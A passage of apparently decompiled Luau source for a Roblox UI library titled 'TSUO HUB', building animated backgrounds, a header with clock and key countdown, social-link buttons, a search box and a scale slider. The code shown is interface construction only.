						BackgroundColor3 = t3.accent:Lerp(Color3.new(1, 1, 1), 0.55),
						BorderSizePixel = 0,
						AnchorPoint = Vector2.new(0.5, 0),
						Position = UDim2.new(0.5, 0, 0, 0),
						Size = UDim2.new(1, 1, 0, 2),
						BackgroundTransparency = 0.18,
						ZIndex = 0
					}, Frame4),
					water = true,
					u = (i - 1) / 21,
					h = 0,
					v = 0
				}
			end

			return
		end

		if Ambient == "grid" then
			for i = 1, 12 do
				local v150 = (i - 1) / 11

				t11[#t11 + 1] = {
					img = v35("Frame", {
						BackgroundColor3 = t3.accent,
						BorderSizePixel = 0,
						AnchorPoint = Vector2.new(0.5, 1),
						Size = UDim2.new(0, 1, 0.52, 0),
						Position = UDim2.new(v150, 0, 1, 0),
						Rotation = (v150 - 0.5) * 44,
						BackgroundTransparency = 0.82,
						ZIndex = 0
					}, Frame3),
					gridV = true
				}
			end

			for i = 1, 9 do
				t11[#t11 + 1] = {
					img = v35("Frame", {
						BackgroundColor3 = t3.accent,
						BorderSizePixel = 0,
						Size = UDim2.new(1, 0, 0, 1),
						Position = UDim2.new(0, 0, 0.5, 0),
						BackgroundTransparency = 0.85,
						ZIndex = 0
					}, Frame3),
					gridH = true,
					prog = (i - 1) / 9
				}
			end

			local Frame4 = v35("Frame", {
				BackgroundColor3 = t3.accent,
				BorderSizePixel = 0,
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0.5, 0, 0.5, 0),
				Size = UDim2.new(1, 0, 0, 12),
				BackgroundTransparency = 0.86,
				ZIndex = 0
			}, Frame3)

			v35("UIGradient", {
				Rotation = 90,
				Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 1),
					NumberSequenceKeypoint.new(0.5, 0.4),
					NumberSequenceKeypoint.new(1, 1)
				})
			}, Frame4)

			local Frame5 = v35("Frame", {
				BackgroundColor3 = t3.accent:Lerp(Color3.new(1, 1, 1), 0.4),
				BorderSizePixel = 0,
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0.5, 0, 0.5, 0),
				Size = UDim2.new(1, 0, 0, 2),
				BackgroundTransparency = 0.25,
				ZIndex = 0
			}, Frame3)

			t11[#t11 + 1] = {
				img = Frame4,
				gridGlow = true
			}
			t11[#t11 + 1] = {
				img = Frame5,
				gridHorizon = true
			}

			return
		end

		if Ambient == "bubbles" then
			for i = 1, 14 do
				local Frame4 = v35("Frame", {
					BackgroundColor3 = t3.accent,
					BorderSizePixel = 0,
					BackgroundTransparency = 0.72,
					AnchorPoint = Vector2.new(0.5, 0.5),
					ZIndex = 0
				}, Frame3)

				v35("UICorner", {
					CornerRadius = UDim.new(1, 0)
				}, Frame4)
				v41(Frame4, t3.accent2, 0.4, 1)

				local Frame5 = v35("Frame", {
					BackgroundColor3 = Color3.new(1, 1, 1),
					BorderSizePixel = 0,
					AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.new(0.32, 0, 0.3, 0),
					Size = UDim2.new(0.3, 0, 0.3, 0),
					BackgroundTransparency = 0.5,
					ZIndex = 0
				}, Frame4)

				v35("UICorner", {
					CornerRadius = UDim.new(1, 0)
				}, Frame5)

				local t14 = {
					img = Frame4,
					bubble = true,
					x = math.random(10, v103 - 10),
					y = v104 + math.random(0, v104),
					r = math.random(4, 12),
					sp = 18 + math.random() * 30,
					ph = math.random() * math.pi * 2,
					wob = 6 + math.random() * 10
				}

				Frame4.Size = UDim2.fromOffset(t14.r * 2, t14.r * 2)
				t11[i] = t14
			end

			return
		end

		if Ambient == "rain" then
			local Frame4 = v35("Frame", {
				BackgroundColor3 = t3.accent,
				BorderSizePixel = 0,
				AnchorPoint = Vector2.new(0.5, 1),
				Position = UDim2.new(0.5, 0, 1, 0),
				Size = UDim2.new(1, 0, 0, 14),
				BackgroundTransparency = 0.9,
				ZIndex = 0
			}, Frame3)

			v35("UIGradient", {
				Rotation = 90,
				Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 1),
					NumberSequenceKeypoint.new(1, 0.72)
				})
			}, Frame4)
			t11[#t11 + 1] = {
				img = Frame4,
				static = true
			}
		end

		local v159 = Ambient == "rain" and 16 or Ambient == "stars" and 22 or 14

		for i = 1, v159 do
			local t15 = {
				img = v127()
			}

			v128(t15, true)
			t11[i] = t15
		end
	end

	v132()
	v47(UIScale, 0.42, {
		Scale = u115
	}, Enum.EasingStyle.Quart)

	local Frame4 = v35("Frame", {
		Size = UDim2.new(1, 0, 0, 56),
		BackgroundTransparency = 1,
		ZIndex = 2
	}, Frame2)
	local Frame5 = v35("Frame", {
		Size = UDim2.new(1, 0, 0, 2),
		Position = UDim2.new(0, 0, 1, -1),
		BackgroundColor3 = t3.accent,
		BorderSizePixel = 0,
		ZIndex = 2
	}, Frame4)

	v35("UIGradient", {
		Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 1),
			NumberSequenceKeypoint.new(0.5, 0.4),
			NumberSequenceKeypoint.new(1, 1)
		})
	}, Frame5)

	local Frame6 = v35("Frame", {
		Size = UDim2.fromOffset(34, 34),
		Position = UDim2.fromOffset(16, 11),
		BackgroundColor3 = t3.accent2,
		BorderSizePixel = 0,
		ZIndex = 3
	}, Frame4)

	v40(Frame6, 9)

	local UIGradient3 = v35("UIGradient", {
		Rotation = 55,
		Color = ColorSequence.new(t3.accent, t3.accent2)
	}, Frame6)

	v40(v35("ImageLabel", {
		Size = UDim2.new(1, 0, 1, 0),
		BackgroundTransparency = 1,
		Image = v98.Logo or "rbxassetid://10734897102", ImageColor3 = t3.accent,
		ScaleType = Enum.ScaleType.Crop,
		ZIndex = 4
	}, Frame6), 9)

	local TextButton = v35("TextButton", {
		Size = UDim2.new(1, 0, 1, 0),
		BackgroundTransparency = 1,
		AutoButtonColor = false,
		Text = "",
		ZIndex = 5
	}, Frame6)

	v58(TextButton, 0.9)

	local TextLabel = v35("TextLabel", {
		Size = UDim2.fromOffset(240, 22),
		Position = UDim2.fromOffset(60, 9),
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansExtraBold,
		TextSize = 16,
		TextColor3 = t3.txt,
		RichText = true,
		TextXAlignment = Enum.TextXAlignment.Left,
		TextYAlignment = Enum.TextYAlignment.Center,
		Text = "",
		ZIndex = 3
	}, Frame4)

	v109(function()
		local v168 = v74(v98.Title or "TSUO HUB")

		if v98.SubTitle then
			if v98.SubTitle ~= "" then
				local dim = t3.dim

				v168 ..= string.format("  <font color=\"#%02x%02x%02x\" size=\"11\">", math.floor(dim.R * 255 + 0.5), math.floor(dim.G * 255 + 0.5), math.floor(dim.B * 255 + 0.5)) .. v74(v98.SubTitle) .. "</font>"
			end
		end

		TextLabel.Text = v168
		TextLabel.TextColor3 = t3.txt
	end)

	local Frame7 = v35("Frame", {
		Size = UDim2.fromOffset(0, 22),
		AutomaticSize = Enum.AutomaticSize.X,
		Position = UDim2.fromOffset(60, 30),
		BackgroundTransparency = 1,
		ZIndex = 3
	}, Frame4)

	v35("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal,
		Padding = UDim.new(0, 8),
		VerticalAlignment = Enum.VerticalAlignment.Center
	}, Frame7)

	local u171
	local Frame8 = v35("Frame", {
		Size = UDim2.fromOffset(0, 22),
		AutomaticSize = Enum.AutomaticSize.X,
		BackgroundColor3 = t3.accent2,
		BackgroundTransparency = 0.78,
		BorderSizePixel = 0,
		LayoutOrder = 1,
		ZIndex = 3
	}, Frame7)

	v40(Frame8, 8); Frame8.Visible = false
	v110(Frame8, "BackgroundColor3", "accent2")

	local v173 = v41(Frame8, t3.accent, 0.45, 1.8)

	v109(function()
		v173.Color = t3.accent
	end)

	local Frame9 = v35("Frame", {
		Size = UDim2.fromOffset(0, 22),
		AutomaticSize = Enum.AutomaticSize.X,
		BackgroundTransparency = 1,
		ZIndex = 4
	}, Frame8)

	v35("UIListLayout", {
		FillDirection = Enum.FillDirection.Horizontal,
		Padding = UDim.new(0, 6),
		VerticalAlignment = Enum.VerticalAlignment.Center
	}, Frame9)
	v35("UIPadding", {
		PaddingLeft = UDim.new(0, 8),
		PaddingRight = UDim.new(0, 10)
	}, Frame9)

	Frame9.Visible = false
        local Frame10 = v35("Frame", {
		Size = UDim2.fromOffset(14, 14),
		BackgroundTransparency = 1,
		LayoutOrder = 1,
		ZIndex = 4
	}, Frame9)

	v40(Frame10, 7)

	local v176 = v41(Frame10, t3.accent, 0, 1.4)
	local Frame11 = v35("Frame", {
		Size = UDim2.fromOffset(1.6, 5),
		AnchorPoint = Vector2.new(0.5, 1),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		BackgroundColor3 = t3.accent,
		BorderSizePixel = 0,
		ZIndex = 5
	}, Frame10)

	v40(Frame11, 1)

	local Frame12 = v35("Frame", {
		Size = UDim2.fromOffset(1.6, 3.2),
		AnchorPoint = Vector2.new(0.5, 1),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		Rotation = 90,
		BackgroundColor3 = t3.accent,
		BorderSizePixel = 0,
		ZIndex = 5
	}, Frame10)

	v40(Frame12, 1)

	local Frame13 = v35("Frame", {
		Size = UDim2.fromOffset(3, 3),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		BackgroundColor3 = t3.accent,
		BorderSizePixel = 0,
		ZIndex = 6
	}, Frame10)

	v40(Frame13, 2)
	v109(function()
		v176.Color = t3.accent
		Frame11.BackgroundColor3 = t3.accent
		Frame12.BackgroundColor3 = t3.accent
		Frame13.BackgroundColor3 = t3.accent
	end)

	local TextLabel2 = v35("TextLabel", {
		Size = UDim2.fromOffset(0, 22),
		AutomaticSize = Enum.AutomaticSize.X,
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansExtraBold,
		TextSize = 12,
		TextColor3 = t3.lav,
		Text = "--:--:--",
		LayoutOrder = 2,
		ZIndex = 4
	}, Frame9)

	v109(function()
		TextLabel2.TextColor3 = t3.lav
	end)

	local TextLabel3 = v35("TextLabel", {
		Size = UDim2.fromOffset(0, 22),
		AutomaticSize = Enum.AutomaticSize.X,
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansBold,
		TextSize = 11,
		TextColor3 = t3.dim,
		Text = "",
		LayoutOrder = 3,
		ZIndex = 4
	}, Frame9)

	v110(TextLabel3, "TextColor3", "dim")

	local TextLabel4 = v35("TextLabel", {
		Size = UDim2.fromOffset(0, 22),
		AutomaticSize = Enum.AutomaticSize.X,
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansExtraBold,
		TextSize = 11,
		TextColor3 = t3.accent,
		Text = "",
		LayoutOrder = 4,
		ZIndex = 4,
		Visible = false
	}, Frame9)

	v109(function()
		if not u171 or u171 - os.time() > 3600 then
			TextLabel4.TextColor3 = t3.accent
		end
	end)

	local function v183(p61)
		if p61 <= 0 then
			return "KEY EXPIRED"
		end

		local v184 = math.floor(p61 / 86400)
		local v185 = math.floor(p61 % 86400 / 3600)
		local v186 = math.floor(p61 % 3600 / 60)

		if v184 > 0 then
			return string.format("KEY %dd %dh", v184, v185)
		end

		if v185 > 0 then
			return string.format("KEY %dh %dm", v185, v186)
		end

		return string.format("KEY %dm", v186)
	end

	local n5 = 0
	local u188
	local u189
	local u190

	table.insert(t8, RunService.Heartbeat:Connect(function(i)
		if Frame and not Frame.Visible then
			return
		end

		n5 += i

		if n5 < 0.5 then
			return
		end

		n5 = 0

		local i, H = pcall(function()
			return os.date("*t")
		end)

		if i and type(H) == "table" then
			local i = string.format("%02d:%02d", H.hour, H.min)

			if i ~= u188 then
				u188 = i
				TextLabel2.Text = i
				Frame11.Rotation = (H.min / 60) * 360
				Frame12.Rotation = ((H.hour % 12) / 12) * 360 + (H.min / 60) * 30
			end

			local i = string.format("%02d/%02d", H.day, H.month)

			if i ~= u189 then
				u189 = i
				TextLabel3.Text = i
			end
		end

		if u171 then
			local i = v183(u171 - os.time())

			if i ~= u190 then
				u190 = i
				TextLabel4.Text = i
				TextLabel4.TextColor3 = ((u171 - os.time()) <= 3600) and Color3.fromRGB(255, 90, 96) or t3.accent
			end

			if not TextLabel4.Visible then
				TextLabel4.Visible = true
			end
		elseif TextLabel4.Visible then
			TextLabel4.Visible = false
		end
	end))

	if v98.Discord ~= false then
		local Discord = type(v98.Discord) == "string" and v98.Discord or "discord.gg/tsuo"
		local TextButton2 = v35("TextButton", {
			Size = UDim2.fromOffset(0, 22),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundColor3 = t3.accent2,
			AutoButtonColor = false,
			Text = "",
			BorderSizePixel = 0,
			LayoutOrder = 2,
			ZIndex = 3
		}, Frame7)

		v40(TextButton2, 8)

		local UIGradient4 = v35("UIGradient", {
			Rotation = 90,
			Color = ColorSequence.new(t3.accent, t3.accent2)
		}, TextButton2)

		v41(TextButton2, Color3.new(1, 1, 1), 0.82, 1.4)
		v109(function()
			TextButton2.BackgroundColor3 = t3.accent2
			UIGradient4.Color = ColorSequence.new(t3.accent, t3.accent2)
		end)
		v51(TextButton2, 8)
		v58(TextButton2, 0.95)

		local Frame14 = v35("Frame", {
			Size = UDim2.fromOffset(0, 22),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundTransparency = 1,
			ZIndex = 4
		}, TextButton2)

		v35("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal,
			Padding = UDim.new(0, 6),
			VerticalAlignment = Enum.VerticalAlignment.Center
		}, Frame14)
		v35("UIPadding", {
			PaddingLeft = UDim.new(0, 9),
			PaddingRight = UDim.new(0, 11)
		}, Frame14)

		TextButton2.Visible = false
        local Frame15 = v35("Frame", {
			Size = UDim2.fromOffset(15, 11),
			BackgroundColor3 = Color3.new(1, 1, 1),
			BorderSizePixel = 0,
			LayoutOrder = 1,
			ZIndex = 4
		}, Frame14)

		v40(Frame15, 5)
		v40(v35("Frame", {
			Size = UDim2.fromOffset(5, 5),
			Rotation = 45,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromOffset(4, 11),
			BackgroundColor3 = Color3.new(1, 1, 1),
			BorderSizePixel = 0,
			ZIndex = 4
		}, Frame15), 1)

		local t16 = {}

		for i = 0, 2 do
			t16[i] = v35("Frame", {
				Size = UDim2.fromOffset(2, 2),
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0.5, (i - 1) * 4, 0.5, -1),
				BackgroundColor3 = t3.accent2,
				BorderSizePixel = 0,
				ZIndex = 5
			}, Frame15)
			v40(t16[i], 1)
		end

		v109(function()
			for _, v in pairs(t16) do
				v.BackgroundColor3 = t3.accent2
			end
		end)
		v35("TextLabel", {
			Size = UDim2.fromOffset(0, 22),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundTransparency = 1,
			Font = Enum.Font.BuilderSansExtraBold,
			TextSize = 12,
			TextColor3 = Color3.new(1, 1, 1),
			Text = Discord,
			LayoutOrder = 2,
			ZIndex = 4
		}, Frame14)
		table.insert(t8, TextButton2.MouseButton1Click:Connect(function()
			if type(setclipboard) == "function" then
				setclipboard("https://" .. Discord)
			end

			obj:Notify({
				Title = "Discord",
				Type = "info",
				Content = "Invite copied: " .. Discord,
				Duration = 3
			})
		end))
	end

	if v98.Youtube then
		local Youtube = type(v98.Youtube) == "string" and v98.Youtube or "youtube.com/@tsuo"
		local TextButton2 = v35("TextButton", {
			Size = UDim2.fromOffset(0, 22),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundColor3 = t3.accent2,
			BackgroundTransparency = 0.55,
			AutoButtonColor = false,
			Text = "",
			BorderSizePixel = 0,
			LayoutOrder = 3,
			ZIndex = 3
		}, Frame7)

		v40(TextButton2, 8)
		v110(TextButton2, "BackgroundColor3", "accent2")

		local v207 = v41(TextButton2, t3.accent, 0.45, 1.8)

		v109(function()
			v207.Color = t3.accent
		end)
		v51(TextButton2, 8)
		v58(TextButton2, 0.95)

		local Frame14 = v35("Frame", {
			Size = UDim2.fromOffset(0, 22),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundTransparency = 1,
			ZIndex = 4
		}, TextButton2)

		v35("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal,
			Padding = UDim.new(0, 6),
			VerticalAlignment = Enum.VerticalAlignment.Center
		}, Frame14)
		v35("UIPadding", {
			PaddingLeft = UDim.new(0, 8),
			PaddingRight = UDim.new(0, 10)
		}, Frame14)

		local Frame15 = v35("Frame", {
			Size = UDim2.fromOffset(17, 12),
			BackgroundColor3 = Color3.fromRGB(255, 60, 60),
			BorderSizePixel = 0,
			LayoutOrder = 1,
			ZIndex = 4
		}, Frame14)

		v40(Frame15, 4)
		v35("TextLabel", {
			Size = UDim2.new(1, 0, 1, 0),
			BackgroundTransparency = 1,
			Font = Enum.Font.GothamBold,
			TextSize = 8,
			TextColor3 = Color3.new(1, 1, 1),
			Text = "▶",
			ZIndex = 5
		}, Frame15)
		v35("TextLabel", {
			Size = UDim2.fromOffset(0, 22),
			AutomaticSize = Enum.AutomaticSize.X,
			BackgroundTransparency = 1,
			Font = Enum.Font.BuilderSansExtraBold,
			TextSize = 12,
			TextColor3 = t3.lav,
			Text = "YouTube",
			LayoutOrder = 2,
			ZIndex = 4
		}, Frame14)
		table.insert(t8, TextButton2.MouseButton1Click:Connect(function()
			local v210 = string.find(Youtube, "^https?://") and Youtube or "https://" .. Youtube

			if type(setclipboard) == "function" then
				setclipboard(v210)
			end

			obj:Notify({
				Title = "YouTube",
				Type = "info",
				Content = "Link copied: " .. Youtube,
				Duration = 3
			})
		end))
	end

	local v211 = math.min(190, math.floor(v103 * 0.25))
	local Frame14 = v35("Frame", {
		Size = UDim2.fromOffset(v211, 30),
		AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.new(1, -58, 0, 13),
		BackgroundColor3 = t3.hole,
		BackgroundTransparency = 0.35,
		BorderSizePixel = 0,
		ZIndex = 3
	}, Frame4)

	v40(Frame14, 15)
	v110(Frame14, "BackgroundColor3", "hole")

	local v213 = v41(Frame14, t3.line, 1, 1)

	v110(v213, "Color", "line")

	local v214, v215 = v75(Frame14, t3.lav2)

	v214.Position = UDim2.fromOffset(11, 8)
	v214.ZIndex = 4
	v109(function()
		v215(t3.lav2)
	end)

	Frame14.Visible = false
        local TextBox = v35("TextBox", {
		Size = UDim2.new(1, -58, 1, 0),
		Position = UDim2.fromOffset(32, 0),
		BackgroundTransparency = 1,
		Font = Enum.Font.BuilderSansMedium,
		TextSize = 13,
		TextColor3 = t3.txt,
		PlaceholderText = "search...",
		PlaceholderColor3 = t3.dim,
		Text = "",
		TextXAlignment = Enum.TextXAlignment.Center,
		TextTruncate = Enum.TextTruncate.AtEnd,
		ClearTextOnFocus = false,
		ZIndex = 4
	}, Frame14)

	v110(TextBox, "TextColor3", "txt")
	v110(TextBox, "PlaceholderColor3", "dim")
	table.insert(t8, TextBox.Focused:Connect(function()
		v47(v213, 0.15, {
			Color = t3.accent,
			Transparency = 0.3,
			Thickness = 1.5
		})
		v47(Frame14, 0.22, {
			Size = UDim2.fromOffset(v211 + 28, 30),
			BackgroundTransparency = 0.1
		}, Enum.EasingStyle.Quint)
	end))
	table.insert(t8, TextBox.FocusLost:Connect(function()
		v47(v213, 0.2, {
			Color = t3.line,
			Transparency = 1,
			Thickness = 1
		})
		v47(Frame14, 0.22, {
			Size = UDim2.fromOffset(v211, 30),
			BackgroundTransparency = 0.35
		}, Enum.EasingStyle.Quint)
	end))

	local TextButton2 = v35("TextButton", {
		Size = UDim2.fromOffset(66, 28),
		AnchorPoint = Vector2.new(1, 0),
		Position = UDim2.new(1, -58 - (v211 + 28) - 14, 0, 14),
		BackgroundTransparency = 1,
		Text = "",
		AutoButtonColor = false,
		ZIndex = 3
	}, Frame4)
	local Frame15 = v35("Frame", {
		Size = UDim2.new(1, -6, 0, 4),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		BackgroundColor3 = t3.hole,
		BackgroundTransparency = 0.2,
		BorderSizePixel = 0,
		ZIndex = 3
	}, TextButton2)

	v40(Frame15, 2)
	v110(Frame15, "BackgroundColor3", "hole")

	local Frame16 = v35("Frame", {
		Size = UDim2.new(0.5, 0, 1, 0),
		BackgroundColor3 = t3.accent2,
		BorderSizePixel = 0,
		ZIndex = 3
	}, Frame15)

	v40(Frame16, 2)
	v35("UIGradient", {
		Color = ColorSequence.new(t3.accent2, t3.accent)
	}, Frame16)

	local UIGradient4 = Frame16:FindFirstChildOfClass("UIGradient")
	local Frame17 = v35("Frame", {
		Size = UDim2.fromOffset(12, 12),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		BackgroundColor3 = Color3.new(1, 1, 1),
		BorderSizePixel = 0,
		ZIndex = 5
	}, Frame15)

	v40(Frame17, 7)

	local v222 = v41(Frame17, t3.accent, 0.2, 2)

	v109(function()
		v222.Color = t3.accent
		Frame16.BackgroundColor3 = t3.accent2

		if UIGradient4 then
			UIGradient4.Color = ColorSequence.new(t3.accent2, t3.accent)
		end
	end)

	local function v223()
		local v224 = (u115 - 0.65) / 0.65

		Frame17.Position = UDim2.new(v224, 0, 0.5, 0)
		Frame16.Size = UDim2.new(v224, 0, 1, 0)
	end

	v223()
	table.insert(t8, TextButton2.MouseEnter:Connect(function()
		v47(Frame17, 0.12, {
			Size = UDim2.fromOffset(14, 14)
		})
		v47(v222, 0.12, {
			Transparency = 0
		})
	end))
	table.insert(t8, TextButton2.MouseLeave:Connect(function()
		if not u116 then
			v47(Frame17, 0.15, {
				Size = UDim2.fromOffset(12, 12)
			})
			v47(v222, 0.15, {
				Transparency = 0.2
			})
		end
	end))

	local TextLabel5 = v35("TextLabel", {
		Size = UDim2.fromOffset(44, 18),
		AnchorPoint = Vector2.new(0.5, 1),
		BackgroundColor3 = t3.panel2,
		Font = Enum.Font.BuilderSansBold,
		TextSize = 11,
		TextColor3 = t3.txt,
		Text = "",
		Visible = false,
		BorderSizePixel = 0,
		ZIndex = 50
	}, Frame4)

	v40(TextLabel5, 6)

	local v226 = v41(TextLabel5, t3.accent, t3.bAccent, 1)

	v109(function()
		TextLabel5.BackgroundColor3 = t3.panel2
		TextLabel5.TextColor3 = t3.txt
		v226.Color = t3.accent
	end)

	local u227 = -math.huge

	local function v228(p62)
		local X = Frame15.AbsolutePosition.X
		local X2 = Frame15.AbsoluteSize.X

		if X2 <= 1 then
			return
		end

		local v231 = (p62 - X) / X2
		local v232 = math.clamp(v231, 0, 1)

		if math.abs(v231 - v232) > 0.03 and os.clock() - u227 > 0.6 then
			u227 = os.clock()
			v54(TextButton2)
		end

		u115 = 0.65 + v232 * 0.65
		Frame17.Position = UDim2.new(v232, 0, 0.5, 0)
		Frame16.Size = UDim2.new(v232, 0, 1, 0)
		TextLabel5.Text = math.floor(u115 * 100 + 0.5) .. "%"
		TextLabel5.Position = UDim2.new(1, TextButton2.Position.X.Offset - 66 + math.floor(v232 * 54) + 6, 0, 12)
	end

	table.insert(t8, TextButton2.InputBegan:Connect(function(input)
		if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
			return
		end

		u116 = true
		v47(Frame17, 0.1, {
			Size = UDim2.fromOffset(16, 16)
		})
		v47(v222, 0.1, {
			Transparency = 0
		})
		TextLabel5.Text = math.floor(u115 * 100 + 0.5) .. "%"
		TextLabel5.Visible = true
	end))
	table.insert(t8, UserInputService.InputChanged:Connect(function(input)
		if not u116 then
			return
		end

		if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then
			return
		end

		v228(input.Position.X)
	end))
	table.insert(t8, UserInputService.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			if u116 then
				u116 = false
				TextLabel5.Visible = false
				v47(UIScale, 0.2, {
					Scale = u115
				}, Enum.EasingStyle.Quart)
				v47(Frame17, 0.2, {
					Size = UDim2.fromOffset(12, 12)
				}, Enum.EasingStyle.Back)
				v47(v222, 0.2, {
					Transparency = 0.2
				})
			end
		end
	end))

	local TextButton3 = v35("TextButton", {
		Size = UDim2.fromOffset(30, 30),
		Position = UDim2.new(1, -44, 0, 13),
		BackgroundColor3 = t3.accent2,
		BackgroundTransparency = 1,
		AutoButtonColor = false,
		Text = "",
		BorderSizePixel = 0,
		ZIndex = 3
	}, Frame4)

	v40(TextButton3, 15)

	local Frame18 = v35("Frame", {
		Size = UDim2.fromOffset(13, 2),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		BackgroundColor3 = t3.dim,
		BorderSizePixel = 0,
		ZIndex = 4
	}, TextButton3)

	v110(Frame18, "BackgroundColor3", "dim")
	v40(Frame18, 1)
	v51(TextButton3, 15)
	v58(TextButton3, 0.85)
	table.insert(t8, TextButton3.MouseEnter:Connect(function()
		TextButton3.BackgroundColor3 = t3.accent2
		v47(TextButton3, 0.12, {
			BackgroundTransparency = 0.6
		})
		v47(Frame18, 0.12, {
			BackgroundColor3 = Color3.new(1, 1, 1),
			Size = UDim2.fromOffset(15, 2)
		})
	end))
	table.insert(t8, TextButton3.MouseLeave:Connect(function()
		v47(TextButton3, 0.15, {
			BackgroundTransparency = 1
		})
		v47(Frame18, 0.15, {
			BackgroundColor3 = t3.dim,
			Size = UDim2.fromOffset(13, 2)
		})
	end))

	local ScrollingFrame, v236, v237, Frame19, Frame20, Frame21, v241, v242, v243, Frame22

	do
		local Frame23 = v35("Frame", {
			Size = UDim2.new(1, 0, 1, -56),
			Position = UDim2.fromOffset(0, 56),
			BackgroundTransparency = 1,
			ZIndex = 1
		}, Frame2)
		local Frame24 = v35("Frame", {
			Size = UDim2.new(0, 62, 1, 0),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			ZIndex = 1
		}, Frame23)

		ScrollingFrame = v35("ScrollingFrame", {
			Size = UDim2.new(1, 0, 1, 0),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			ScrollBarThickness = 0,
			ScrollingDirection = Enum.ScrollingDirection.Y,
			ScrollBarImageTransparency = 1,
			CanvasSize = UDim2.new(),
			AutomaticCanvasSize = Enum.AutomaticSize.Y,
			ZIndex = 3
		}, Frame24)
		v35("UIListLayout", {
			Padding = UDim.new(0, 8),
			SortOrder = Enum.SortOrder.LayoutOrder,
			HorizontalAlignment = Enum.HorizontalAlignment.Center
		}, ScrollingFrame)
		v42(ScrollingFrame, 12, 12, 0, 0)

		local TextLabel6 = v35("TextLabel", {
			Size = UDim2.fromOffset(200, 16),
			Visible = false,
			BackgroundTransparency = 1,
			Font = Enum.Font.BuilderSansBold,
			TextSize = 13,
			TextColor3 = t3.txt,
			TextTransparency = 1,
			TextXAlignment = Enum.TextXAlignment.Left,
			Text = "",
			ZIndex = 90
		}, Frame2)
		local UIStroke = v35("UIStroke", {
			ApplyStrokeMode = Enum.ApplyStrokeMode.Contextual,
			Color = t3.panel,
			Thickness = 1.4,
			Transparency = 1
		}, TextLabel6)
		local Frame25 = v35("Frame", {
			Size = UDim2.fromOffset(5, 5),
			Position = UDim2.fromOffset(-11, 6),
			BackgroundColor3 = t3.accent,
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			ZIndex = 90
		}, TextLabel6)

		v40(Frame25, 3)
		v109(function()
			Frame25.BackgroundColor3 = t3.accent
		end)
		v236 = function(p63, p64)
			TextLabel6.Text = p64

			local Scale = UIScale.Scale

			if Scale < 0.01 then
				Scale = 1
			end

			TextLabel6.Position = UDim2.fromOffset(66, ((p63.AbsolutePosition - Frame2.AbsolutePosition) / Scale).Y + math.floor((p63.AbsoluteSize.Y / Scale - 16) / 2))
			TextLabel6.Visible = true
			v47(TextLabel6, 0.16, {
				TextTransparency = 0,
				Position = UDim2.fromOffset(72, TextLabel6.Position.Y.Offset)
			}, Enum.EasingStyle.Quint)
			v47(UIStroke, 0.16, {
				Transparency = 0.45
			})
			v47(Frame25, 0.16, {
				BackgroundTransparency = 0.05
			})
		end
		v237 = function()
			v47(TextLabel6, 0.14, {
				TextTransparency = 1,
				Position = UDim2.fromOffset(67, TextLabel6.Position.Y.Offset)
			})
			v47(UIStroke, 0.14, {
				Transparency = 1
			})
			v47(Frame25, 0.14, {
				BackgroundTransparency = 1
			})
			task.delay(0.16, function()
				if TextLabel6.TextTransparency > 0.9 then
					TextLabel6.Visible = false
				end
			end)
		end

		local u251
		local u252
		local t17 = {}
		local u254
		local u255
		local u256
		local v257
		local v258
		local v259

		if v105 > 0 then
			local Frame26 = v35("Frame", {
				Size = UDim2.new(0, v105, 1, 0),
				Position = UDim2.new(1, -v105, 0, 0),
				BackgroundTransparency = 1,
				BorderSizePixel = 0,
				ZIndex = 1
			}, Frame23)
			local ViewportFrame = v35("ViewportFrame", {
				Size = UDim2.new(1, -24, 1, -62),
				Position = UDim2.fromOffset(12, 16),
				BackgroundTransparency = 1,
				Ambient = Color3.fromRGB(190, 185, 205),
				LightColor = Color3.new(1, 1, 1),
				LightDirection = Vector3.new(-0.3, -1, -0.6),
				ZIndex = 3
			}, Frame26)
			local Camera = v35("Camera", {}, ViewportFrame)

			ViewportFrame.CurrentCamera = Camera; ViewportFrame.Visible = false
                        pcall(function() local _av = v35("ImageLabel", { Size = UDim2.new(1, -24, 1, -70), Position = UDim2.fromOffset(12, 16), BackgroundTransparency = 1, Image = "rbxthumb://type=Avatar&id="..tostring(LocalPlayer.UserId).."&w=420&h=420", ScaleType = Enum.ScaleType.Fit, ZIndex = 4 }, Frame26); v40(_av, 12) end)
			Camera.FieldOfView = 35

			local accent
			local Frame27 = v35("Frame", {
				BackgroundTransparency = 1,
				Visible = false,
				BorderSizePixel = 0,
